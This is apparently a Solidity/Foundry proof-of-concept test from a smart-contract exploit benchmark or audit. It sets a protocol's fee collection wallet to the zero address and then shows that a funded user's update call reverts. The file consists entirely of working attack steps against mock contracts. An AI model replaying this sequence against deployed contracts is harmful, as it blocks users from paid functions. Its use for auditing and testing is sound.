// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9012_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address user = address(0xBEEF);
        _victim(user);
        _attacker(address(this));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();

        bytes32 pid = bytes32(uint256(0x1234));
        bytes32 reqId = _createAgent(user, pid);
        _fundUser(user);

        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature("setFeeCollectionWalletAddress(address)", address(0))
        );
        assertTrue(ok, "zero fee wallet accepted");

        vm.prank(user);
        vm.expectRevert();
        blueprint.updateWorkerDeploymentConfig(address(mockToken), pid, reqId, "updated");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createAgent(address user, bytes32 pid) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createAgentWithToken(
            pid, "proposal", workerAddress, "url", address(mockToken)
        );
    }

    function _fundUser(address user) private {
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
